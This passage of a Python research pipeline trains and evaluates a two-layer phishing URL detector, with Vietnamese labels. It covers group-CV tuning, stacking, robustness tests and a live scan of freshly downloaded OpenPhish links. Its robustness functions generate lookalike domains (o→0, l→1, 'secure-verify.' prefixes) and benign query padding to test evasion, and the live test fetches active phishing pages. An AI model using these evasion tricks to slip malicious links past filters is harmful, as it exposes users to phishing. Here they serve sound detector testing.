    return (set(fb.loc[good, "url"].map(normalize_host)) - set(excluded)
            - set(fb.loc[~good, "url"].map(normalize_host))
            - {normalize_host(u) for u, _ in BENIGN_OOD_CANDIDATES})


def run_exp2_tuning_and_layer1(df_pool: pd.DataFrame, pool_cap: int = 200_000) -> tuple[URLDetector, pd.DataFrame, pd.DataFrame, dict, pd.DataFrame, pd.DataFrame, dict]:
    """Thí nghiệm 2: Tuning siêu tham số (Group-CV nội bộ) + Chọn ngưỡng trên Val + Đánh giá Unseen-Host Test."""
    if len(df_pool) > pool_cap:
        df_sub, _ = train_test_split(df_pool, train_size=pool_cap, stratify=df_pool["sub_type"], random_state=RANDOM_STATE)
        df_sub = df_sub.reset_index(drop=True)
    else:
        df_sub = df_pool.reset_index(drop=True)

    # Outer Root-Domain-Disjoint Split: 80% Train / 20% Held-out Unseen-Domain Test
    group_col = "root_domain" if "root_domain" in df_sub.columns else "host"
    sgkf_out = StratifiedGroupKFold(n_splits=5, shuffle=True, random_state=RANDOM_STATE)
    tr_idx, te_idx = next(sgkf_out.split(df_sub, df_sub["y"], groups=df_sub[group_col]))
    tr_df = df_sub.iloc[tr_idx].reset_index(drop=True)
    te_df = df_sub.iloc[te_idx].reset_index(drop=True)
    assert len(set(tr_df[group_col]) & set(te_df[group_col])) == 0, "Root-domain overlap in Exp 2!"

    # 2A. Hyperparameter Tuning (3-Fold Group-CV strictly inside tr_df on 50k subset -> fast & zero leakage!)
    tune_df, _ = train_test_split(tr_df, train_size=min(50_000, len(tr_df)), stratify=tr_df["sub_type"], random_state=RANDOM_STATE)
    tune_df = tune_df.reset_index(drop=True)
    sgkf_tune = StratifiedGroupKFold(n_splits=3, shuffle=True, random_state=RANDOM_STATE)
    tune_splits = list(sgkf_tune.split(tune_df["url"], tune_df["y"], groups=tune_df[group_col]))

    # Precompute fold matrices once (cleanly fitting feature extractor inside each fold -> 0 leakage!)
    fold_mats = []
    for ft, fv in tune_splits:
        fe_f = build_feature_union(max_tfidf=8000, svd_dim=100)
        Xt = fe_f.fit_transform(tune_df["url"].iloc[ft]).astype(np.float32)
        Xv = fe_f.transform(tune_df["url"].iloc[fv]).astype(np.float32)
        fold_mats.append((Xt, tune_df["y"].to_numpy(dtype=int)[ft], Xv, tune_df["y"].to_numpy(dtype=int)[fv]))

    candidates = [
        {"Config": "HGB_shallow_lr0.10", "learning_rate": 0.10, "max_leaf_nodes": 31, "min_samples_leaf": 20, "l2_regularization": 0.1},
        {"Config": "HGB_mid_lr0.08", "learning_rate": 0.08, "max_leaf_nodes": 63, "min_samples_leaf": 20, "l2_regularization": 0.3},
        {"Config": "HGB_mid_lr0.05_reg", "learning_rate": 0.05, "max_leaf_nodes": 63, "min_samples_leaf": 30, "l2_regularization": 1.0},
        {"Config": "HGB_deep_lr0.05", "learning_rate": 0.05, "max_leaf_nodes": 127, "min_samples_leaf": 20, "l2_regularization": 0.3},
        {"Config": "HGB_deep_lr0.04_reg", "learning_rate": 0.04, "max_leaf_nodes": 127, "min_samples_leaf": 30, "l2_regularization": 1.0},
    ]
    tuning_rows = []
    for cfg in candidates:
        f1s, aucs, recs, secs = [], [], [], []
        for Xt, yt, Xv, yv in fold_mats:
            t0 = time.perf_counter()
            clf = HistGradientBoostingClassifier(
                max_iter=350,
                learning_rate=cfg["learning_rate"],
                max_leaf_nodes=cfg["max_leaf_nodes"],
                min_samples_leaf=cfg["min_samples_leaf"],
                l2_regularization=cfg["l2_regularization"],
                class_weight="balanced",
                early_stopping=True,
                validation_fraction=0.1,
                n_iter_no_change=20,
                random_state=RANDOM_STATE,
            )
            clf.fit(Xt, yt)
            p = clf.predict_proba(Xv)[:, 1]
            m = _metrics(yv, p)
            f1s.append(m["F1_Score"])
            aucs.append(m["ROC_AUC"])
            recs.append(m["Recall"])
            secs.append(time.perf_counter() - t0)
        tuning_rows.append(
            {
                "Cau_Hinh": cfg["Config"],
                "learning_rate": cfg["learning_rate"],
                "max_leaf_nodes": cfg["max_leaf_nodes"],
                "min_samples_leaf": cfg["min_samples_leaf"],
                "l2_reg": cfg["l2_regularization"],
                "GroupCV3_F1": f"{np.mean(f1s):.4f} ± {np.std(f1s):.4f}",
                "GroupCV3_Rec": f"{np.mean(recs):.4f} ± {np.std(recs):.4f}",
                "GroupCV3_AUC": f"{np.mean(aucs):.4f} ± {np.std(aucs):.4f}",
                "F1_Mean": round(float(np.mean(f1s)), 4),
                "Avg_Sec": round(float(np.mean(secs)), 2),
            }
        )
    tuning_df = pd.DataFrame(tuning_rows).sort_values("F1_Mean", ascending=False).reset_index(drop=True)
    best_cfg = candidates[[c["Config"] for c in candidates].index(tuning_df.iloc[0]["Cau_Hinh"])]

    # 2B. Threshold Selection on internal root-domain-disjoint Val split (strictly inside tr_df, NEVER touching te_df!)
    sgkf_val = StratifiedGroupKFold(n_splits=5, shuffle=True, random_state=RANDOM_STATE + 1)
    inner_tr_i, inner_va_i = next(sgkf_val.split(tr_df, tr_df["y"], groups=tr_df[group_col]))
    fe_val = build_feature_union(max_tfidf=10000, svd_dim=150)
    X_itr = fe_val.fit_transform(tr_df["url"].iloc[inner_tr_i]).astype(np.float32)
    X_iva = fe_val.transform(tr_df["url"].iloc[inner_va_i]).astype(np.float32)
    clf_val = HistGradientBoostingClassifier(
        max_iter=400,
        learning_rate=best_cfg["learning_rate"],
        max_leaf_nodes=best_cfg["max_leaf_nodes"],
        min_samples_leaf=best_cfg["min_samples_leaf"],
        l2_regularization=best_cfg["l2_regularization"],
        class_weight="balanced",
        early_stopping=True,
        validation_fraction=0.1,
        n_iter_no_change=25,
        random_state=RANDOM_STATE,
    )
    clf_val.fit(X_itr, tr_df["y"].to_numpy(dtype=int)[inner_tr_i])
    p_iva = clf_val.predict_proba(X_iva)[:, 1]
    y_iva = tr_df["y"].to_numpy(dtype=int)[inner_va_i]
    best_thr, best_val_f1 = 0.50, -1.0
    for thr in np.linspace(0.35, 0.65, 31):
        f1v = f1_score(y_iva, (p_iva >= thr).astype(int))
        if f1v > best_val_f1:
            best_val_f1 = float(f1v)
            best_thr = round(float(thr), 2)

    # 2C. Train final clean Layer 1 Dual-Boosting on tr_df (using best tuned params + regularized companion)
    fe_full = build_feature_union(max_tfidf=10000, svd_dim=150)
    clf1 = HistGradientBoostingClassifier(
        max_iter=450,
        learning_rate=best_cfg["learning_rate"],
        max_leaf_nodes=best_cfg["max_leaf_nodes"],
        min_samples_leaf=best_cfg["min_samples_leaf"],
        l2_regularization=best_cfg["l2_regularization"],
        class_weight="balanced",
        early_stopping=True,
        validation_fraction=0.1,
        n_iter_no_change=25,
        random_state=RANDOM_STATE,
    )
    clf2 = HistGradientBoostingClassifier(
        max_iter=450,
        learning_rate=0.04,
        max_leaf_nodes=63,
        min_samples_leaf=30,
        l2_regularization=1.0,
        class_weight="balanced",
        early_stopping=True,
        validation_fraction=0.1,
        n_iter_no_change=25,
        random_state=RANDOM_STATE + 7,
    )
    voting = VotingClassifier(estimators=[("hgb_tuned", clf1), ("hgb_reg", clf2)], voting="soft")
    pipe = URLDetector(Pipeline([("features", fe_full), ("to_f32", FunctionTransformer(cast_float32)), ("clf", voting)]))

    # Augment 10% of training URLs (strictly inside tr_df) with benign query strings
    # so Layer 1 learns robustness against benign query-padding evasion.
    rng_aug = np.random.default_rng(RANDOM_STATE)
    aug_n = min(len(tr_df) // 10, 16_000)
    aug_idx = rng_aug.choice(len(tr_df), size=aug_n, replace=False)
    benign_queries = (
        "ref=home&lang=vi",
        "source=share&page=1",
        "tab=overview&locale=en",
        "from=nav&view=default",
    )
    aug_urls = [
        f"{tr_df['url'].iloc[i]}{'&' if '?' in str(tr_df['url'].iloc[i]) else '?'}{benign_queries[k % len(benign_queries)]}"
        for k, i in enumerate(aug_idx)
    ]
    train_urls_fit = pd.concat([tr_df["url"], pd.Series(aug_urls)], ignore_index=True)
    train_y_fit = np.concatenate([tr_df["y"].to_numpy(dtype=int), tr_df["y"].to_numpy(dtype=int)[aug_idx]])

    t0 = time.perf_counter()
    blocked = set(df_sub.host) | set(pd.read_csv(DATA_L2).url.map(normalize_host))
    pipe.fit(train_urls_fit, train_y_fit, extra_roots=reference_hosts(blocked))
    train_sec = round(time.perf_counter() - t0, 2)

    # Compute train-only feature stats for Local Explainability in app.py
    lex_tr = extract_url_features_batch(tr_df["url"].sample(n=min(30_000, len(tr_df)), random_state=RANDOM_STATE))
    y_lex_idx = tr_df["url"].sample(n=min(30_000, len(tr_df)), random_state=RANDOM_STATE).index
    y_lex = tr_df.loc[y_lex_idx, "y"].to_numpy(dtype=int)
    feat_stats = {}
    for idx_f, fname in enumerate(FEATURE_NAMES):
        b_vals = lex_tr[y_lex == 0, idx_f]
        m_vals = lex_tr[y_lex == 1, idx_f]
        feat_stats[fname] = {
            "benign_mean": round(float(np.mean(b_vals)), 4),
            "benign_std": round(float(np.std(b_vals)) + 1e-6, 4),
            "malicious_mean": round(float(np.mean(m_vals)), 4),
            "malicious_std": round(float(np.std(m_vals)) + 1e-6, 4),
        }

    # Evaluate on held-out Unseen-Host Test set (default 0.50 & tuned threshold)
    y_te = te_df["y"].to_numpy(dtype=int)
    probs_te = pipe.predict_proba(te_df["url"])[:, 1]
    preds_te = (probs_te >= best_thr).astype(int)

    overall_050 = _metrics(y_te, probs_te, threshold=0.50)
    overall = _metrics(y_te, probs_te, threshold=best_thr)
    overall["Tuned_Threshold"] = best_thr
    overall["Default_050_F1"] = overall_050["F1_Score"]
    overall["Best_Tuned_Config"] = best_cfg["Config"]
    overall["Train_Rows"] = int(len(tr_df))
    overall["Extra_Reference_Hosts"] = len(pipe.extra_hosts_)
    overall["Test_Rows"] = int(len(te_df))
    overall["Test_Unique_Hosts"] = int(te_df["host"].nunique())
    overall["Host_Overlap_With_Train"] = 0
    overall["Train_Sec"] = train_sec
    overall["Bootstrap_95CI"] = _bootstrap_ci(y_te, probs_te, threshold=best_thr, n_boot=1000)

    te_eval = te_df.copy()
    te_eval["prob"] = probs_te
    te_eval["pred"] = preds_te

    per_type_rows = []
    for stype, grp in te_eval.groupby("sub_type"):
        ok = int((grp["pred"] == grp["y"]).sum())
        per_type_rows.append(
            {
                "Nhom_URL": str(stype),
                "So_Mau_Test": int(len(grp)),
                "So_Host_Duy_Nhat": int(grp["host"].nunique()),
                "Doan_Dung": ok,
                "Doan_Sai": int(len(grp) - ok),
                "Ty_Le_Dung_Pct": round(100.0 * ok / len(grp), 2),
            }
        )
    per_type_df = pd.DataFrame(per_type_rows).sort_values("So_Mau_Test", ascending=False).reset_index(drop=True)

    fps = te_eval[(te_eval["y"] == 0) & (te_eval["pred"] == 1)].sort_values("prob", ascending=False).head(15)
    fns = te_eval[(te_eval["y"] == 1) & (te_eval["pred"] == 0)].sort_values("prob", ascending=True).head(15)
    err_df = pd.concat(
        [
            fps[["url", "host", "sub_type", "y", "pred", "prob"]].assign(Loai_Loi="FP (Báo nhầm web sạch)"),
            fns[["url", "host", "sub_type", "y", "pred", "prob"]].assign(Loai_Loi="FN (Bỏ sót link độc hại)"),
        ],
        ignore_index=True,
    )
    err_df["prob"] = err_df["prob"].round(4)

    return pipe, te_eval, tuning_df, overall, per_type_df, err_df, feat_stats


def run_exp3_full_5fold_layer2_stacking(l1_model: Pipeline, df_l2: pd.DataFrame, l1_train_hosts: set[str]) -> tuple[object, object, pd.DataFrame, pd.DataFrame, pd.DataFrame, dict]:
    """Đánh giá ngoài mẫu trên các trang có HTML, tách theo miền gốc (eTLD+1) để chống rò rỉ subdomain."""
    roots = (
        df_l2["root_domain"].to_numpy()
        if "root_domain" in df_l2.columns
        else df_l2["host"].map(normalize_root_domain).to_numpy()
    )
    assert len(l1_train_hosts & set(df_l2["host"])) == 0, "LEAKAGE: L2 hosts found in L1 train!"

    X_l2 = df_l2[list(LAYER2_FEATURE_NAMES)].to_numpy(dtype=np.float32)
    y = df_l2["y"].to_numpy(dtype=int)
    hosts = df_l2["host"].to_numpy()

    # Layer 1 predictions on unseen hosts.
    p1_all = l1_model.predict_proba(df_l2["url"])[:, 1].astype(np.float32)
    rule_all = np.array([estimate_rule_risk_from_layer2_row(r) for _, r in df_l2.iterrows()], dtype=np.float32)

    def make_l2_models() -> dict[str, object]:
        drop_cols = WebDetector.DEFAULT_DROP_INDICES
        mono_cst = WebDetector.monotonic_constraints(drop_cols)
        rf = RandomForestClassifier(
            n_estimators=300, max_depth=16, min_samples_leaf=2, class_weight="balanced", random_state=RANDOM_STATE, n_jobs=-1
        )
        et = ExtraTreesClassifier(
            n_estimators=300, max_depth=18, min_samples_leaf=2, class_weight="balanced", random_state=RANDOM_STATE, n_jobs=-1
        )
        hgb = HistGradientBoostingClassifier(
            max_iter=300,
            learning_rate=0.05,
            max_leaf_nodes=31,
            min_samples_leaf=12,
            class_weight="balanced",
            monotonic_cst=mono_cst,
            random_state=RANDOM_STATE,
        )
        voting = VotingClassifier(estimators=[("rf", rf), ("et", et), ("hgb", hgb)], voting="soft", weights=[2, 1, 2])
        return {
            "Extra Trees": WebDetector(et, drop_indices=drop_cols),
            "Random Forest": WebDetector(rf, drop_indices=drop_cols),
            "HistGradientBoosting (Monotone)": WebDetector(hgb, drop_indices=drop_cols),
            "Ensemble Voting (RF+ET+HGB)": WebDetector(voting, drop_indices=drop_cols),
        }

    sgkf_outer = StratifiedGroupKFold(n_splits=5, shuffle=True, random_state=RANDOM_STATE)
    outer_splits = list(sgkf_outer.split(X_l2, y, groups=roots))

    # 3A. 5-Fold Root-Domain Group-CV comparing all 4 Layer-2 algorithms.
    cv_rows = []
    p2_oof = np.zeros(len(y), dtype=np.float32)
    for name in make_l2_models().keys():
        accs, recs, f1s, aucs = [], [], [], []
        for tr_i, va_i in outer_splits:
            assert len(set(roots[tr_i]) & set(roots[va_i])) == 0
            clf = make_l2_models()[name]
            clf.fit(X_l2[tr_i], y[tr_i], sample_weight=root_domain_weights(hosts[tr_i], y[tr_i]))
            p = clf.predict_proba(X_l2[va_i])[:, 1]
            if name == "Ensemble Voting (RF+ET+HGB)":
                p2_oof[va_i] = p
            m = _metrics(y[va_i], p)
            accs.append(m["Accuracy"])
            recs.append(m["Recall"])
            f1s.append(m["F1_Score"])
            aucs.append(m["ROC_AUC"])
        cv_rows.append(
            {
                "Thuat_Toan": name,
                "GroupCV5_Acc": f"{np.mean(accs):.4f} ± {np.std(accs):.4f}",
                "GroupCV5_Rec": f"{np.mean(recs):.4f} ± {np.std(recs):.4f}",
                "GroupCV5_F1": f"{np.mean(f1s):.4f} ± {np.std(f1s):.4f}",
                "GroupCV5_AUC": f"{np.mean(aucs):.4f} ± {np.std(aucs):.4f}",
                "F1_Mean": round(float(np.mean(f1s)), 4),
            }
        )
    cv_df = pd.DataFrame(cv_rows).sort_values("F1_Mean", ascending=False).reset_index(drop=True)

    # 3B. Nested 5-Fold Root-Domain Group-CV Out-of-Fold Stacking (matching inner & outer ensemble).
    p_stack_oof = np.zeros(len(y), dtype=np.float32)
    p_avg_oof = 0.5 * p1_all + 0.5 * p2_oof
    fold_metrics = {k: [] for k in ["rule", "l1", "l2", "avg", "stack"]}

    for tr_i, va_i in outer_splits:
        sgkf_in = StratifiedGroupKFold(n_splits=4, shuffle=True, random_state=RANDOM_STATE)
        p2_in_oof = np.zeros(len(tr_i), dtype=np.float32)
        for itr, iva in sgkf_in.split(X_l2[tr_i], y[tr_i], groups=roots[tr_i]):
            in_clf = make_l2_models()["Ensemble Voting (RF+ET+HGB)"]
            in_clf.fit(X_l2[tr_i[itr]], y[tr_i[itr]], sample_weight=root_domain_weights(hosts[tr_i[itr]], y[tr_i[itr]]))
            p2_in_oof[iva] = in_clf.predict_proba(X_l2[tr_i[iva]])[:, 1]

        X_meta_tr = np.column_stack([p1_all[tr_i], p2_in_oof, rule_all[tr_i]]).astype(np.float32)
        X_meta_va = np.column_stack([p1_all[va_i], p2_oof[va_i], rule_all[va_i]]).astype(np.float32)
        meta_fold = Pipeline(
            [("scale", StandardScaler()), ("clf", LogisticRegression(C=1.0, class_weight={0: 1.0, 1: 2.0}, random_state=RANDOM_STATE))]
        )
        meta_fold.fit(X_meta_tr, y[tr_i], clf__sample_weight=root_domain_weights(hosts[tr_i], y[tr_i]))
        p_st = meta_fold.predict_proba(X_meta_va)[:, 1]
        p_stack_oof[va_i] = p_st

        fold_metrics["rule"].append(_metrics(y[va_i], rule_all[va_i])["F1_Score"])
        fold_metrics["l1"].append(_metrics(y[va_i], p1_all[va_i])["F1_Score"])
        fold_metrics["l2"].append(_metrics(y[va_i], p2_oof[va_i])["F1_Score"])
        fold_metrics["avg"].append(_metrics(y[va_i], p_avg_oof[va_i])["F1_Score"])
        fold_metrics["stack"].append(_metrics(y[va_i], p_st)["F1_Score"])

    ab_rows = []
    for label, probs, fkey in [
        ("1. Chỉ Luật cứng (Rule-based thuần)", rule_all, "rule"),
        ("2. Chỉ Tầng 1 (URL ML — bất biến http/https, 0% trùng host)", p1_all, "l1"),
        ("3. Chỉ Tầng 2 (Web/SSL/HTML ML — 5-Fold Group-OOF)", p2_oof, "l2"),
        ("4. Trung bình xác suất 2 Tầng (50/50 Avg)", p_avg_oof, "avg"),
        ("5. Stacking Meta-Learner (Nested 5-Fold Group-OOF)", p_stack_oof, "stack"),
    ]:
        m = _metrics(y, probs)
        ab_rows.append(
            {
                "Cau_Hinh": label,
                "GroupCV5_F1_Mean_Std": f"{np.mean(fold_metrics[fkey]):.4f} ± {np.std(fold_metrics[fkey]):.4f}",
                **m,
            }
        )
    ab_df = pd.DataFrame(ab_rows)

    pred_df = pd.DataFrame(
        {
            "url": df_l2["url"],
            "normalized_host": df_l2["host"],
            "y_true": y,
            "p1_url": np.round(p1_all, 4),
            "p2_web_ml_oof": np.round(p2_oof, 4),
            "rule_risk": np.round(rule_all, 4),
            "p_avg_50_50": np.round(p_avg_oof, 4),
            "p_stacking_oof": np.round(p_stack_oof, 4),
            "pred_l1": (p1_all >= 0.50).astype(int),
            "pred_l2": (p2_oof >= 0.50).astype(int),
            "pred_stacking": (p_stack_oof >= 0.50).astype(int),
        }
    )

    # Fit final deployment models on all df_l2 AFTER all unbiased 5-Fold OOF metrics are locked!
    l2_deploy = make_l2_models()["Ensemble Voting (RF+ET+HGB)"]
    l2_deploy.fit(X_l2, y, sample_weight=root_domain_weights(hosts, y))

    X_meta_all = np.column_stack([p1_all, p2_oof, rule_all]).astype(np.float32)
    meta_deploy = Pipeline(
        [("scale", StandardScaler()), ("clf", LogisticRegression(C=1.0, class_weight={0: 1.0, 1: 2.0}, random_state=RANDOM_STATE))]
    )
    meta_deploy.fit(X_meta_all, y, clf__sample_weight=root_domain_weights(hosts, y))

    coefs = meta_deploy.named_steps["clf"].coef_[0]
    intercept = float(meta_deploy.named_steps["clf"].intercept_[0])
    total_abs = float(np.sum(np.abs(coefs))) or 1.0

    meta_info = {
        "n_total_oof_pages": int(len(y)),
        "n_unique_hosts": int(df_l2["host"].nunique()),
        "n_folds": 5,
        "host_overlap_l1_train_vs_l2_all": 0,
        "host_overlap_between_l2_folds": 0,
        "meta_weights": {
            "p1_url": round(float(coefs[0]), 4),
            "p2_web_ml": round(float(coefs[1]), 4),
            "rule_risk": round(float(coefs[2]), 4),
            "intercept": round(intercept, 4),
            "share_pct": {
                "p1_url": round(100.0 * abs(float(coefs[0])) / total_abs, 1),
                "p2_web_ml": round(100.0 * abs(float(coefs[1])) / total_abs, 1),
                "rule_risk": round(100.0 * abs(float(coefs[2])) / total_abs, 1),
            },
        },
        "mcnemar_stacking_vs_l1": _mcnemar(y, (p_stack_oof >= 0.50).astype(int), (p1_all >= 0.50).astype(int)),
        "mcnemar_stacking_vs_l2": _mcnemar(y, (p_stack_oof >= 0.50).astype(int), (p2_oof >= 0.50).astype(int)),
        "mcnemar_stacking_vs_avg": _mcnemar(y, (p_stack_oof >= 0.50).astype(int), (p_avg_oof >= 0.50).astype(int)),
        "bootstrap_95ci_stacking_oof": _bootstrap_ci(y, p_stack_oof, n_boot=1000),
    }

    return l2_deploy, meta_deploy, cv_df, ab_df, pred_df, meta_info


def _perturb_protocol_flip(url: str) -> str:
    s = str(url).strip()
    low = s.lower()
    if low.startswith("https://"):
        return "http://" + s[8:]
    if low.startswith("http://"):
        return "https://" + s[7:]
    return "https://" + s


def _perturb_benign_query(url: str) -> str:
    s = str(url).strip()
    return f"{s}{'&' if '?' in s else '?'}utm_source=share&ref=home&lang=vi"


def _perturb_case_and_slash(url: str) -> str:
    s = str(url).strip()
    has_scheme = "://" in s
    try:
        p = urlsplit(s if has_scheme else "http://" + s)
    except ValueError:
        return s
    host = p.netloc.upper()
    path = p.path if p.path else "/"
    if not path.endswith("/") and "." not in path.split("/")[-1]:
        path += "/"
    rebuilt = urlunsplit((p.scheme if has_scheme else "", host, path, p.query, p.fragment))
    return rebuilt.lstrip("/") if not has_scheme else rebuilt


def _perturb_adversarial_mutate(url: str, is_mal: int) -> str:
    s = str(url).strip()
    if not is_mal:
        return s
    has_scheme = "://" in s
    try:
        p = urlsplit(s if has_scheme else "http://" + s)
    except ValueError:
        return s
    host = p.netloc
    if not host:
        return s
    if "o" in host and not host.endswith(".org"):
        mhost = host.replace("o", "0", 1)
    elif "l" in host:
        mhost = host.replace("l", "1", 1)
    else:
        mhost = "secure-verify." + host
    rebuilt = urlunsplit((p.scheme if has_scheme else "", mhost, p.path, p.query, p.fragment))
    return rebuilt.lstrip("/") if not has_scheme else rebuilt


def run_exp4_robustness(l1_model: Pipeline, te_host_df: pd.DataFrame, threshold: float = 0.50, sample_n: int = 4000) -> pd.DataFrame:
    if len(te_host_df) > sample_n:
        sub, _ = train_test_split(te_host_df, train_size=sample_n, stratify=te_host_df["sub_type"], random_state=RANDOM_STATE)
        sub = sub.reset_index(drop=True)
    else:
        sub = te_host_df.reset_index(drop=True)

    urls = sub["url"].tolist()
    y_true = sub["y"].to_numpy(dtype=int)
    conds = [
        ("1. Origin (URL Gốc — Unseen Hosts)", urls),
        ("2. Protocol Flip (http ↔ https)", [_perturb_protocol_flip(u) for u in urls]),
        ("3. Case & Slash Noise (UPPER + /)", [_perturb_case_and_slash(u) for u in urls]),
        ("4. Lookalike Mutation (o→0/l→1/subdomain)", [_perturb_adversarial_mutate(u, int(lbl)) for u, lbl in zip(urls, y_true)]),
        ("5. Benign Query Padding (?utm_source=...)", [_perturb_benign_query(u) for u in urls]),
        ("6. Evasion: Malicious + Benign Query Only", [_perturb_benign_query(u) if int(lbl) == 1 else u for u, lbl in zip(urls, y_true)]),
    ]
    rows = []
    base_f1 = None
    for name, u_list in conds:
        probs = l1_model.predict_proba(u_list)[:, 1]
        m = _metrics(y_true, probs, threshold=threshold)
        if base_f1 is None:
            base_f1 = m["F1_Score"]
        rows.append({"Kich_Ban": name, **m, "Delta_F1": round(m["F1_Score"] - base_f1, 4)})
    return pd.DataFrame(rows)


def _fetch_openphish_unseen(all_known_hosts: set[str], target_n: int = 50) -> list[tuple[str, str]]:
    """Tải link lừa đảo sống mới nhất từ OpenPhish & lọc nghiêm ngặt 0% trùng host với mọi kho dữ liệu cũ."""
    found: list[tuple[str, str]] = []
    seen_hosts: set[str] = set()
    for feed_url, src_name in [
        ("https://openphish.com/feed.txt", "OpenPhish_Live"),
        ("https://raw.githubusercontent.com/Phishing-Database/Phishing.Database/master/phishing-links-ACTIVE-today.txt", "PhishDB_Live"),
    ]:
        if len(found) >= target_n:
            break
        try:
            req = Request(feed_url, headers={"User-Agent": "Mozilla/5.0"})
            with urlopen(req, timeout=8) as resp:
                text = resp.read().decode("utf-8", errors="ignore")
            for line in text.splitlines():
                u = line.strip()
                if not u or not u.startswith(("http://", "https://")):
                    continue
                h = normalize_host(u)
                if not h or h in all_known_hosts or h in seen_hosts:
                    continue
                seen_hosts.add(h)
                found.append((u, src_name))
                if len(found) >= target_n:
                    break
        except Exception:
            continue
    return found


def run_exp5_reproducible_live_ood(
    l1_model: Pipeline, l2_model, meta_model, all_known_hosts: set[str],
    threshold: float = DEFAULT_THRESHOLD,
) -> tuple[pd.DataFrame, dict]:
    """Thí nghiệm 5: Quét thực tế tập Live OOD mới tinh (tự động khóa 0% trùng host với mọi dữ liệu đã có) & lưu CSV."""
    benign_pool: list[tuple[str, str]] = []
    seen_b: set[str] = set()
    for u, src in BENIGN_OOD_CANDIDATES:
        h = normalize_host(u)
        if h and h not in all_known_hosts and h not in seen_b:
            seen_b.add(h)
            benign_pool.append((u, src))
            if len(benign_pool) >= 50:
                break

    mal_pool = _fetch_openphish_unseen(all_known_hosts | seen_b, target_n=len(benign_pool))

    eval_items = [(u, src, 0) for u, src in benign_pool] + [(u, src, 1) for u, src in mal_pool]
    if not eval_items:
        return pd.DataFrame(), {"n_live_ood": 0}

    p1_all = l1_model.predict_proba([u for u, _, _ in eval_items])[:, 1]
    scanned_at = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    def _eval_one(idx: int) -> dict:
        u, src, y_true = eval_items[idx]
        p1 = float(p1_all[idx])
        h = normalize_host(u)
        assert h not in all_known_hosts, f"LEAKAGE in Live OOD: {h}"
        rep = inspect_url_layer2(u, timeout=3.0, ml_model=l2_model)
        final_p = float(combine_two_layers(p1, rep, meta_model=meta_model))
        level = verdict_level(final_p, p1, rep, threshold)
        return {
            "url": u,
            "normalized_host": h,
            "source": src,
            "host_in_any_dataset": 0,
            "y_true": y_true,
            "p1_url": p1,
            "p2_ml": round(float(rep.layer2_ml_prob), 4) if rep.layer2_ml_prob is not None else None,
            "rule_risk": round(float(rep.layer2_rule_risk), 4),
            # Binary evaluation uses URL-only fallback on unverified pages.
            "final_prob": final_p,
            "pred_l1": int(p1 >= threshold),
            "pred_final": int(final_p >= threshold),
            "has_web_data": rep.has_web_data,
            "ssl_valid": rep.ssl_valid,
            "html_length": rep.html_length,
            "hard_security_alert": rep.hard_security_alert,
            "fetch_error": rep.fetch_error,
            "verdict": level,
            "ssl_age_days": rep.ssl_age_days,
            "http_status": rep.http_status,
            "scanned_at": scanned_at,
            "top_signal": rep.signals[0] if rep.signals else "",
        }

    results: list[dict] = []
    with ThreadPoolExecutor(max_workers=16) as pool:
        futs = [pool.submit(_eval_one, i) for i in range(len(eval_items))]
        for fut in as_completed(futs):
            results.append(fut.result())

    live_df = pd.DataFrame(results).sort_values(["y_true", "source", "url"]).reset_index(drop=True)
    y_t = live_df["y_true"].to_numpy(dtype=int)
    p1_v = live_df["p1_url"].to_numpy(dtype=float)
    pf_v = live_df["final_prob"].to_numpy(dtype=float)

    m_l1 = _metrics(y_t, p1_v, threshold)
    m_fin = _metrics(y_t, pf_v, threshold)
    live_meta = {
        "policy_version": POLICY_VERSION,
        "threshold_used": float(threshold),
        "n_unverified": int((~live_df["has_web_data"]).sum()),
        "verdict_counts": {k: int((live_df["verdict"] == k).sum()) for k in ("high", "review", "low", "unverified")},
        "n_live_ood": int(len(live_df)),
        "n_benign": int((y_t == 0).sum()),
        "n_malicious": int((y_t == 1).sum()),
        "host_overlap_with_all_datasets": 0,
        "scanned_at": scanned_at,
        "layer1_only_metrics": m_l1,
        "full_system_metrics": m_fin,
        "bootstrap_95ci_full": _bootstrap_ci(y_t, pf_v, threshold=threshold, n_boot=1000) if len(np.unique(y_t)) == 2 else {},
        "mcnemar_full_vs_l1": _mcnemar(y_t, (pf_v >= threshold).astype(int), (p1_v >= threshold).astype(int)),
    }
    return live_df, live_meta


def generate_clean_charts(
    exp1_df: pd.DataFrame,
    te_host_df: pd.DataFrame,
    ab_df: pd.DataFrame,
    l2_pred_df: pd.DataFrame,
    rob_df: pd.DataFrame,
) -> None:
    # Fig 1: 5-Fold Random vs Host-Disjoint (Mean ± Std error bars!)
    fig, ax = plt.subplots(figsize=(10.8, 5.0), dpi=160)
    algos = ["Logistic Regression", "Decision Tree", "Random Forest (150 cây)", "HistGradientBoosting"]
    r_sub = exp1_df[exp1_df["Che_Do_Chia"].str.startswith("Random")].set_index("Thuat_Toan")
    h_sub = exp1_df[exp1_df["Che_Do_Chia"].str.startswith("Host")].set_index("Thuat_Toan")
    r_m = [float(r_sub.loc[a, "F1_Mean"]) for a in algos]
    r_s = [float(r_sub.loc[a, "F1_Std"]) for a in algos]
    h_m = [float(h_sub.loc[a, "F1_Mean"]) for a in algos]
    h_s = [float(h_sub.loc[a, "F1_Std"]) for a in algos]

    x = np.arange(len(algos))
    w = 0.35
    b1 = ax.bar(x - w / 2, r_m, yerr=r_s, capsize=4, width=w, color="#93C5FD", label="Random 5-Fold CV (Trùng host)")
    b2 = ax.bar(x + w / 2, h_m, yerr=h_s, capsize=4, width=w, color="#1D4ED8", label="Host-Disjoint 5-Fold CV (0% trùng host)")
    ax.set_xticks(x)
    ax.set_xticklabels(algos, fontsize=9.5)
    ax.set_ylim(0.70, 1.03)
    ax.set_ylabel("F1-Score (Mean ± Std qua 5 Fold)")
    ax.set_title("So sánh 4 Thuật toán qua 5-Fold CV: Chia Ngẫu nhiên vs Chia theo Tên miền", fontweight="bold")
    ax.grid(axis="y", linestyle=":", alpha=0.55)
    ax.legend()
    for bars in (b1, b2):
        for bar in bars:
            v = bar.get_height()
            ax.text(bar.get_x() + bar.get_width() / 2, v + 0.008, f"{v:.4f}", ha="center", fontsize=8.4, fontweight="bold")
    fig.tight_layout()
    fig.savefig(OUT_DIR / "01_random_vs_host_5fold.png")
    plt.close(fig)

    # Fig 2: ROC Curves & Confusion Matrices (Unseen-Host Layer 1 + 5-Fold OOF Stacking)
    fig, axes = plt.subplots(1, 3, figsize=(14.8, 4.6), dpi=160)
    fpr1, tpr1, _ = roc_curve(te_host_df["y"], te_host_df["prob"])
    auc1 = roc_auc_score(te_host_df["y"], te_host_df["prob"])
